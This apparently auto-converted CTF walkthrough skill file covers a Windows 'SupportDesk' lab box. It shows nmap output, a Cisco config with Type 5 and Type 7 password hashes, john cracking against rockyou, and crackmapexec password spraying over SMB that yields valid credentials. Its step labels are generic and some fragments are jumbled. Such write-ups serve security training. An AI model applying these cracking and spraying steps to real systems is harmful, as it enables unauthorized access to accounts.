---
id: challenge-walkthrough-e2eb40
name: Walkthrough (e8f6ba)
description: 1,Recon Page check There is a login page, but we did not have any valid credit. To be honest, I can also find the login button is not working and it would not redirect us to the other pages or give us any error messages. But we can get something interesting from login as guest There are online tools to crack type 7 hashes http://www.firewall.cx/cisco-technical-knowledgebase/cisco-routers/358-cisco-type7-password-crack.html Then we can get $uperP@ssword and Q4)sJu\Y8qz*A3?d port 445 Then we get the result SupportDesk\hazard:stealth1agent IPC$ is a share used for interprocess communications. Typ
category: misc
triggers: [walkthrough, encoding, ctf 11]
tools: [file, john, smbclient, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-e9381fee1e4d
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket]
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-e9381fee1e4d.json` (`TECH-C76F3537D9062D56`)
**Source validation:** `imported`

## When to use

- Walkthrough
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 10.0 | http-methods: |_ Potentially risky methods: TRACE | http-cookie-flags: | /: | PHPSESSID: |_ httponly flag not set |_http-server-header: Microsoft-IIS/10.0 | http-title: Support Login Page |_Requested resource was login.php 135/tcp open msrpc Microsoft Windows RPC 445/tcp open microsoft-ds? 5985/tcp open http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) |_http-server-header: Microsoft-HTTPAPI/2.0 |_http-title: Not Found 49669/tcp o

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: version 12.2 no service pad service password-encryption ! isdn switch-type basic-5ess ! hostname ios-1 ! security passwords min-length 12 enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91 ! username rout3r password 7 0242114B0E143F015F5D1E161713 username admin privilege 15 password 7 02375012182C1A1D751618034F36415408 ! ! ip ssh authentication-retries 5 ip ssh version 2 ! ! router bgp 100 synchronization bgp log-neighbor-changes bgp dampening network 192.168.0.0Â mask {target_ip} timers bgp 3 9 redistribute connected ! ip classless ip route 0.0.0.0 0.0.0.0 {target_ip} ! ! access-list 101 permit ip any any dialer-list 1 protocol ip list 101 ! no ip http server no ip http secure-server ! line vty 0 4 session-timeout 600 authorization exec SSH transport input ssh

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91 Cisco Type 5 salted md5 username rout3r password 7 0242114B0E143F015F5D1E161713 username admin privilege 15 password 7 02375012182C1A1D751618034F36415408 Cisco Type 7 Custom, reversible

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: root@kali# /opt/john/run/john --wordlist=/usr/share/wordlists/rockyou.txt level5_hash Using default input encoding: UTF-8 Loaded 1 password hash (md5crypt, crypt(3) $1$ [MD5 256/256 AVX2 8x3]) Will run 3 OpenMP threads Press 'q' or Ctrl-C to abort, almost any other key for status stealth1agent (?) 1g 0:00:00:15 DONE (2019-08-20 19:54) 0.06631g/s 232443p/s 232443c/s 232443C/s steaua17..steall3 Use the "--show" option to display all of the cracked passwords reliably Session completed

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: root@kali# cat passwords stealth1agent $uperP@ssword Q4)sJu\Y8qz*A3?d root@kali# cat users rout3r admin hazard

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
smbclient -L //{target_ip}
Password for [WORKGROUP\wither]:
session setup failed: NT_STATUS_ACCESS_DENIED

But the guest account could not access.

I would use the before passwords and usernames to crack them.

crackmapexec smb {target_ip} -u usernames -p passwords

SMB         {target_ip}    445    SUPPORTDESK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:SUPPORTDESK) (domain:SupportDesk) (signing:False) (SMBv1:False)
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:stealth1agent STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:$uperP@ssword STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:stealth1agent STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:$uperP@ssword STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [+] SupportDesk\hazard:stealth1agent
```

## Placeholders to review

`WORKGROUP`, `NT_STATUS_ACCESS_DENIED`, `SMB`, `SUPPORTDESK`, `STATUS_LOGON_FAILURE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
